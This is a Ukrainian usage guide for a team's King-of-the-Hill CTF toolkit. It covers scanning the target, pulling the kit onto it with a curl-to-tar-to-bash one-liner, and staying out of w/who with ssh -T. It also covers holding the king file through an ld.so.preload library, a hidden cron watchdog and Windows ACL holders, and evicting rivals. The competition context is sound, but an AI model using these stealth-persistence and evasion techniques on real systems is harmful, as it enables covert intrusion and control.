# USAGE — як користуватись kit'ом

Покроково: від «нічого не встановлено» до «гора наша і тримається».
Команди дані з позначкою, **де** їх виконувати:

| Позначка | Де |
|---|---|
| `[WIN]` | Windows-хост (git-bash/PowerShell) — підготовка |
| `[KALI]` | Kali VM, `10.8.<G>.x` |
| `[TARGET]` | ціль `10.0.<G>0.10`, після того як дістали shell |
| `[TARGET/root]` | те саме, але вже з root |

`<G>` — номер нашої групи. `10.8.1.x → 10.0.10.10`, `10.8.8.x → 10.0.80.10`.
Тег команди за замовчуванням — **`mohyla`**; `-t` перекриває.

---

## 0.0 Де що запускається (і чому саме там)

Головне правило безпеки: **скіл на цілі — мінімум**. Усе, що можна порахувати
на своїй Kali, рахується на Kali: там наш інструментарій, наші логи, і **жодного
нашого файлу в оцінюваному каталозі**.

| Скрипт | Де | Чому саме там |
|---|---|---|
| `build.sh`, `verify-kit.sh`, `normalize.sh` | `[WIN]` / WSL | компіляція; на цілі компілятора може не бути |
| `install-tools.sh` | `[KALI]` | ставить тулзи, не має сенсу на цілі |
| `push.sh` | `[WIN]` | доставка на Kali |
| `teamenv.sh` | `[KALI]` | читає **наш** VPN-інтерфейс |
| `kothscan.sh` | `[KALI]` | сканує ціль **ззовні**; `-b host -U root` ходить на ціль лише за виводом |
| `summarize.sh` | `[KALI]` | читає `runs/` на Kali |
| **`deploy.sh`** | `[TARGET/root]` | мусить поставити файли на цілі |
| **`kingd`** | `[TARGET/root]` | стереже файл на цілі |
| **`kothmon.sh`** | `[TARGET/root]` | читає `/proc` цілі |
| **`kick.sh`** | `[TARGET/root]` | вбиває процеси на цілі |
| `kgremove`, `procscan` | `[TARGET/root]` | працюють із `/proc` і `ld.so.preload` цілі |

**Скіл на цілі зведений до:** `/root/.kc/` (один каталог, 0700), `/etc/ld.so.preload`
(один рядок), `/etc/cron.d/.kc` (один файл), `/dev/shm/.kc.{pid,lock}` (tmpfs).
`kothscan.sh -b host` пише на ціль лише `/tmp/.ks` — **не** `/root`.

### Чому не «все на Kali»

`kingd`/`kick.sh` працюють із процесами й файлами **на цілі**; ззовні їх не
замінити. Але й тримати їх на цілі довше, ніж треба, не варто: це наш слід.

---

## 0. Перед етапом (один раз, за 30 хв)

### 0.1 Зібрати

```bash
# [WIN] у WSL, не в cmd
wsl -d Ubuntu
cd /mnt/d/OMP/bestctf-koth
./build.sh                      # компіляція, без root
sudo TAG=mohyla ./build.sh --check   # + тести (пишуть /root/king.txt, /etc/ld.so.preload)
```

Очікувано: `dist ready` і `ALL PASS`.

### 0.2 Доставити на Kali

```bash
# [WIN]
bash scripts/push.sh --dest kali@192.168.157.133 -i /mnt/c/Users/User/.ssh/kali_ctf
```

Очікувано: `staged on kali@…:~/ctf/kothkit` і список файлів.

### 0.3 Доставити тулзи на Kali

```bash
# [KALI]
sudo ~/ctf/kothkit/install-tools.sh
~/ctf/kothkit/kothscan.sh -l
```

`-l` показує, що є, а що ні. Мінімум для етапу: `nmap`, `nikto`, `nuclei`, `ffuf`, `whatweb`, `linpeas`.

### 0.4 Вимкнути AI (правило 3.6 — 30% балів)

```bash
# [WIN] закрити VS Code / Cursor / Copilot / будь-які локальні асистенти,
#      у браузері — жодних вкладок з чатами.
#      /etc/hosts-блок: див. docs/RULES-MAP.md §4
```

---

## 1. Етап почався — зайти

```bash
# [KALI]
~/ctf/kothkit/kothscan.sh -H 10.0.<G>0.10 -b web
~/ctf/kothkit/summarize.sh ./runs/latest
```

`summarize.sh` дає фіксований порядок: сервіси → фінгерпринт → nuclei critical/high → шляхи → креденшели → privesc-сигнали.

Перше, що шукати в тріажі: `.git/config`, `.env`, `backup.zip`, `NOPASSWD`, версія софту з відомим CVE.

> ⚠ **Скан видно суперникам.** Кожен `kothscan.sh` — тисяча запитів у спільний
> `access.log`, де є і їхні логи. Скануй **до** захоплення гори й **один раз**;
> деталі та як зменшити слід — `docs/SCANNERS.md` §«Головний ризик: сканер видно».

Далі — `docs/PRIVESC-LINUX.md` §0 (90-секундний тріаж).

---

## 1.4 Звідки взяти свою адресу і ціль

Не вписуй `<G>` руками — він виводиться з VPN-конфігу за правилом 3.2
(`10.8.<G>.x → 10.0.<G>0.10`):

```bash
# [KALI] після підняття тунелю
~/ctf/kothkit/teamenv.sh
# our_ip   = 10.8.5.7
# iface    = wg0
# group    = 5   (правило 3.2: 10.8.<G>.x -> 10.0.<G>0.10)
# target   = 10.0.50.10

# машинний режим — для підстановки в інші скрипти
TARGET=$(~/ctf/kothkit/teamenv.sh --target-only)
./kothscan.sh -H "$TARGET" -b web          # або взагалі без -H: підставить сам
```

`teamenv.sh` читає **живий інтерфейс** (`ip -4 addr`), а не припущення: OpenVPN
видає адресу динамічно, і в `.ovpn` її може не бути. WireGuard-конфіг
(`Address = 10.8.5.7/32`) використовується як запасне джерело.

| Схема | Ціль |
|---|---|
| `10.8.<G>.x` | `10.0.<G>0.10` — автоматично |
| `172.30.88.x`, `10.10.x.x` | не виводиться: вкажи `--target` явно |

---

## 1.5 SSH так, щоб нас не було видно у `w`

`w`, `who` і `last` читають **utmp**: запис створюється, коли ssh відкриває
псевдотермінал (pty). Без pty запису немає — нас не видно в списку сесій.

```bash
# [KALI] неінтерактивна команда: pty не потрібен, і саме він нас видає
ssh -T root@10.0.<G>0.10 'id; cat /root/king.txt'

# [KALI] локальні тунелі теж без pty
ssh -T -N -L 9000:127.0.0.1:6379 root@10.0.<G>0.10
```

| Ситуація | Прапорець | Чому |
|---|---|---|
| виконати команду й вийти | `-T` | pty не потрібен, нас не видно в `w` |
| `ssh -N -L` / `-D` тунель | `-T -N` | те саме |
| `scp` / `rsync` | не потрібно | вони вже без pty |
| **інтерактивний shell** | **без `-T`** | pty потрібен — інакше немає стрілок, `top`, `vim`, `sudo` з паролем, job control |

```bash
# [KALI] інтерактив — навпаки, pty обов'язковий
ssh root@10.0.<G>0.10
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

> **Межа:** `-T` прибирає **запис у utmp**, тобто невидимість для `w`/`who`/`last`.
> Він **не** приховує сам факт з'єднання: `ss -tnp`, `sshd`-лог і `/var/log/auth.log`
> на цілі бачать наш IP і час. Проти уважного суперника `-T` — це «не світитись у
> списку сесій», а не «бути невидимим».
>
> Друга межа: поки ми самі сидимо в інтерактивній сесії (а для роботи це потрібно),
> ми **в** `w`. `-T` має сенс для фонових задач і тунелів, а не для робочої сесії.

---

## 2. Стали root — взяти гору

### 2.1 Доставити kit на ціль

Найшвидше — з Kali по http:

```bash
# [KALI] у теці з kit'ом
cd ~/ctf/kothkit && tar -czf kit.tgz . && python3 -m http.server 8080
```

```bash
# [TARGET] одна команда
mkdir -p /root/.kc && cd /root/.kc && curl -s http://10.8.<G>.x:8080/kit.tgz | tar -xzf - \
  && bash deploy.sh
```

Або без http, якщо вже є ssh:

```bash
# [KALI]
tar -C ~/ctf/kothkit -czf - . | ssh root@10.0.<G>0.10 'mkdir -p /root/.kc && tar -C /root/.kc -xzf -'
```

### 2.2 Що робить `deploy.sh`

```
[1/6] staging /root/.kc            ← 0700, kingd/kgremove/procscan/kothmon/kingguard.so
[2/6] king.txt -> mohyla           ← chattr -i -a перед записом
[3/6] starting kingd               ← pid у /dev/shm/.kc.pid, затримка 100 мс
[4/6] LD_PRELOAD layer             ← /etc/ld.so.preload -> /root/.kc/kingguard.so
[5/6] watchdog cron                ← /etc/cron.d/.kc, kingd --once щохвилини
[6/6] verify                       ← kingd --status
```

Корисні прапорці:

```bash
# [TARGET/root]
bash deploy.sh                      # тег mohyla, preload, 100 мс
bash deploy.sh --no-preload         # тільки демон + cron (тихіше, без ld.so.preload)
bash deploy.sh --interval 50        # агресивніше відновлення
bash deploy.sh --ro                 # + bind-mount ro після кожного запису
```

### 2.3 Перевірити, що гора справді наша

```bash
# [TARGET/root]
/root/.kc/kingd --status        # exit 0 і held=1
cat /root/king.txt              # рівно: mohyla
lsattr /root/king.txt           # --------------e------- (i і a)
```

> **Важливо:** перевіряй **саме те**, що читає скоринг — `cat /root/king.txt`.
> Якщо `kingd --status` каже `held=1`, а `kothmon.sh` — `[NOT OURS]`, значить
> теги розійшлися: `deploy.sh` пише його і в `/root/.kc/tag`, і в
> `/etc/kingguard.tag`, обидва мають збігатися.

---

## 3. Тримати — дашборд

```bash
# [TARGET/root] живий екран, оновлення кожні 3 с
/root/.kc/kothmon.sh -t mohyla

# [TARGET/root] один знімок у лог (для cron або після етапу)
/root/.kc/kothmon.sh -l 1 -o /root/.kc/mon.log -t mohyla
```

| Секція | Що показує | На що реагувати |
|---|---|---|
| `king` | вміст, прапорці, mount, inode, mtime | `[NOT OURS]` → щось зламалось |
| `who` | сесії, `last` | новий pts = суперник зайшов |
| `net` | established + listeners | новий listener = чужий бекдор |
| `proc` | шели, трансфери, видалені exe | `python3` з чужим аргументом |
| `hidden` | PID-и повз `ps`, `ld.so.preload` | будь-що → чужий руткіт |
| `tamper` | підмінені бінарники, unix-сокети | `SCRIPT(!) lsattr`, `socket: owner=root` |
| `loot` | writable PATH, свіжі SUID | свіжий SUID = чужий бекдор |
| `flags` | `flag*.txt`, `/usr/games/flag` | безкоштовні бали |

### 3.1 Якщо `hidden` або `tamper` щось показав

```bash
# [TARGET/root] спершу прибрати preload — інакше всі утиліти брешуть
/root/.kc/kgremove --list          # зберегти як доказ для оргів
/root/.kc/kgremove --purge

# [TARGET/root] потім подивитись, хто ховався
/root/.kc/procscan --compare
/root/.kc/procscan --hidden
```

### 3.2 Вибити суперника — у межах правил, не зачепивши своїх

```bash
# [TARGET/root] спершу подивись, хто є хто
/root/.kc/kick.sh list
#   kali   (notty)  10.8.5.9   друг (без pty)
#   root   pts/3    10.8.5.12  чужий
#   root   (notty)  10.8.5.11  root — перевір!

# прибрати конкретну сесію (dry-run за замовчуванням показує, що буде)
/root/.kc/kick.sh --dry pts 3
/root/.kc/kick.sh pts 3
```

`kick.sh` **не вб'є**:

| Хто | Чому |
|---|---|
| IP з `KICK_FRIENDS` | це тіммейт — передай у пам'яті, не файлом |
| PID з `/root/.kc/protect` | явний захист (напр. власний `kingd`) |
| свій uid / своя сесія | щоб не вибити себе посеред етапу |
| `lightdm`, `seat0`, `:0` | консоль, не ssh |

### IP тіммейтів НЕ зберігаються на цілі

Список IP, яких не можна чіпати, — це **розвідка**: хто отримав root, читає
`/root/.kc/friends` і одразу знає адреси всієї нашої команди. Тому `deploy.sh`
більше **не пише** цей файл, а `kick.sh` приймає список лише в пам'ять:

```bash
# [TARGET/root] правильно: список живе тільки в цьому процесі
KICK_FRIENDS="10.8.5.9 10.8.5.10" /root/.kc/kick.sh list

# або взагалі не лишаючи нічого на цілі — одним ssh-викликом зі своєї Kali:
# [KALI]
KICK_FRIENDS="10.8.5.9 10.8.5.10" ./kick.sh --remote root@10.0.<G>0.10 list
KICK_FRIENDS="10.8.5.9" ./kick.sh --remote root@10.0.<G>0.10 pts 3
```

`--remote` передає сам скрипт по stdin у `bash -s`: на цілі **не створюється
жодного файлу**, усе живе в пам'яті процесу. Це найбезпечніший спосіб.

| Що | Де живе | Хто прочитає |
|---|---|---|
| `KICK_FRIENDS` (env) | пам'ять процесу | ніхто після виходу |
| `--remote` | пам'ять на цілі, ~0 с | ніхто |
| `/root/.kc/friends` (старий шлях) | диск цілі, 0600 | будь-хто з root — **не використовувати** |

`protect` (список PID) лишається на цілі: він нічого не видає, а без нього
`kick.sh` міг би зачепити власний `kingd`.

### 3.2.1 Чи можна поставити кік у цикл? — **Ні.**

| Що | Статус | Чому |
|---|---|---|
| `kick.sh pts 3` один раз | дозволено | «перешкоджати з мірою» (3.3) |
| `while true; do kick.sh …; done` | **бан** | 3.3/3.5/3.9: DoS, CPU, моніторинг це бачить |
| `cron` кожну хвилину з `kick.sh` | **бан** | те саме, тільки повільніше — і легко вбити скоринг |
| `kingd` (перезапис файлу в циклі) | **дозволено** | він **пише свій файл**, а не вбиває чужі процеси |

Різниця принципова: **коло навколо свого файлу** — це утримання гори, штатна
механіка KotH. **Коло навколо чужих процесів** — це вже атака на спільне
середовище, і саме її правило 3.5 називає «нескінченні цикли вбивства
процесів конкурентів».

Правильна автоматизація замість циклу кіків:

```bash
# [TARGET/root] прибрати КОРІНЬ доступу, один раз
sed -i '/<його-ключ>/d' /root/.ssh/authorized_keys     # його ключ
passwd root                                            # його пароль
crontab -l | grep -v '<його-маркер>' | crontab -        # його beacon

# закрити дірку, якою зайшли (PATCH.md) — це 10% балів, а не бан
```

Після цього кікати нікого не треба: заходити йому більше нема чим.

### 3.3 Де дивитись, хто взагалі заходив (логи, а не `who`)

`who` читає **utmp**, і туди не потрапляють `ssh -T`, `scp`, `rsync` і взагалі
будь-яка сесія без pty. Тому `who` показує «нікого», коли суперник уже всередині.
Правда — в логах sshd:

```bash
# [TARGET/root] Debian/Ubuntu-сервер
grep -aE 'Accepted|Failed|session opened' /var/log/auth.log | tail -20

# [TARGET/root] Kali, контейнери, будь-що на systemd — auth.log може не існувати
journalctl -u ssh --no-pager | grep -E 'Accepted|Failed|session opened' | tail -20
```

Що шукати:

| Рядок у лозі | Що означає |
|---|---|
| `Accepted publickey for root from 10.8.5.12` | чужий ключ у `authorized_keys` |
| `Failed password for invalid user admin` | брутфорс (сам по собі не страшний) |
| `session opened for user X` без `pts` | `ssh -T` — саме те, чого не видно у `who` |
| `Connection closed by authenticating user` багато разів | перебирають ключі |
| `Received signal 15; terminating` | хтось перезапускає/вбиває sshd |

`kothmon.sh` (секція `auth`) робить це автоматично і **сам визначає джерело**:
`auth.log` → `secure` → `journald`, і пише, звідки взяв. На Kali без
`auth.log` стара версія показувала порожнечу — це було виправлено.

Справжнє вибивання — прибрати точку входу, а не сесію:

```bash
# [TARGET/root] 1. подивитись, хто це
who -u; ss -tnp state established

# 2. прибрати його точку входу (це і є справжнє вибивання)
sed -i '/attacker-key/d' /root/.ssh/authorized_keys
crontab -l -u www-data | grep -v 'curl\|wget\|/tmp/' | crontab -u www-data -

# 3. і лише потім — одноразовий кік сесії
pkill -KILL -t pts/3
```

> ⚠ `while true; do pkill …; done` — **бан** (3.3/3.5). Одноразовий точковий кік — сіра зона, допустимо після закриття дірки.

---

## 4. Патчити (10% балів за поведінку)

Правило 3.3 прямо заохочує закривати дірки, якими зайшли. Рецепти — `docs/PATCH.md`.
Мінімум:

```bash
# [TARGET/root] 1. патч
# 2. сервіс живий
curl -sS -o /dev/null -w '%{http_code}\n' http://127.0.0.1/    # 200
systemctl is-active <service>
# 3. наш експлойт більше не працює — повторити той самий запит
# 4. зафіксувати
echo "$(date -Is) patched <vuln> in <file>" >> /root/.kc/changes.log
```

**Ніколи:** змінювати права/власника `/root/king.txt` (`chmod`/`chown`/`attrib`) — вони належать організаторам, kit їх не чіпає; видаляти файли прапорців; міняти шлях, який читає скоринг; вбивати health-check платформи.

---

## 5. Відкат (перед ресетом або якщо щось пішло не так)

```bash
# [TARGET/root]
/root/.kc/kgremove --purge                       # зняти preload (статичний!)
kill "$(cat /dev/shm/.kc.pid)" 2>/dev/null       # зупинити демон через pidfile
rm -rf /root/.kc /etc/cron.d/.kc /etc/kingguard.tag
chattr -i -a /root/king.txt
```

> `rm` не прибере `/etc/ld.so.preload`, якщо там наш `.so` — він сам себе захищає.
> Тільки `kgremove`.

---

## 6. Windows-ціль

```powershell
# [TARGET] моніторинг
.\kothmon.ps1 -Mode monitor -Tag mohyla

# [TARGET] утримання
.\kothmon.ps1 -Mode hold -Tag mohyla -Path C:\king.txt
.\kothmon.ps1 -Mode hold -Tag mohyla -Path C:\king.txt -NoTask   # без scheduled task

# [TARGET] відкат
.\kothmon.ps1 -Mode hold -Undo -Path C:\king.txt
```

Що ставить `-Mode hold`:
1. атомарний `icacls /inheritance:r /grant:r` — лише User/Administrators/SYSTEM `(F)`;
2. `attrib +R`;
3. відокремлений процес-холдер (блокує видалення), з підтвердженням готовності;
4. scheduled task, що перепризначає тег щохвилини.

**Жодного `deny`-ACE** — `Everyone`/`Users`/`Authenticated Users` містять `SYSTEM`, і deny вимкнув би скоринг для всіх трьох команд.

Перед `-Mode hold` перевір, чи сервіс скорингу сам не пише у файл:

```powershell
(Get-Item C:\king.txt).LastWriteTime   # двічі, з інтервалом 60 с
```
Якщо час змінюється сам — не став `+R` і холдер, вони зупинять скоринг.

---

## 7. Між етапами (машина ресетиться)

```bash
# [TARGET/root] чекліст після ресету
hostname; uname -r                      # та сама машина?
ls -la /root /root/king.txt             # чи є чужий kit
/root/.kc/kgremove --purge 2>/dev/null  # прибрати чуже, якщо є
cd /root/.kc && bash deploy.sh          # підняти своє
kothmon.sh -t mohyla                    # хто вже встиг зайти
```

---

## 8. Швидка шпаргалка

```bash
# взяти гору
mkdir -p /root/.kc && cd /root/.kc && curl -s http://10.8.<G>.x:8080/kit.tgz | tar -xzf - && bash deploy.sh

# перевірити
/root/.kc/kingd --status; cat /root/king.txt; lsattr /root/king.txt

# дивитись
/root/.kc/kothmon.sh -t mohyla

# чужий руткіт
/root/.kc/kgremove --purge; /root/.kc/procscan --compare

# відкат
/root/.kc/kgremove --purge; kill $(cat /dev/shm/.kc.pid); rm -rf /root/.kc /etc/cron.d/.kc
```

---

## 9. Якщо щось не працює

| Симптом | Причина | Що робити |
|---|---|---|
| `kingd --status` exit ≠ 0 | тег не той або файл перезаписали | `deploy.sh` ще раз; звір `cat /root/king.txt` |
| `kothmon.sh` каже `[NOT OURS]`, а `kingd` — `held=1` | теги в `/root/.kc/tag` і `/etc/kingguard.tag` різні | `deploy.sh -t mohyla` (перезапише обидва) |
| `deploy.sh` не стартує демон | лок тримає попередній | `kill $(cat /dev/shm/.kc.pid)`; `deploy.sh` сам це робить |
| `bash: $'\r': command not found` | CRLF у скрипті | `./scripts/normalize.sh` |
| `rm`/`cat` поводяться дивно | ми самі під preload | `/root/.kc/kgremove --purge` |
| `procscan: cannot open /proc` | нема прав / інший namespace | перевір `id`; спробуй з root |
| `kothscan.sh` нічого не знайшов | сервіс на нестандартному порту | `nmap -Pn -p- --min-rate 1000 10.0.<G>0.10` вручну |

---

## 10. Що читати далі

| Файл | Коли |
|---|---|
| `docs/PLAYBOOK.md` | таймлайн етапу |
| `docs/PRIVESC-LINUX.md` | шукаєш root |
| `docs/PRIVESC-WINDOWS.md` | ціль — Windows |
| `docs/PATCH.md` | закриваєш дірку |
| `docs/RULES-MAP.md` | сумніваєшся, чи можна |
| `docs/SCANNERS.md` | який сканер запускати |
| `CHANGELOG.md` | що змінено і чим перевірено |
| `docs/visual.html` | те саме очима: схема шарів, таймлайн, таблиці (відкрити в браузері) |
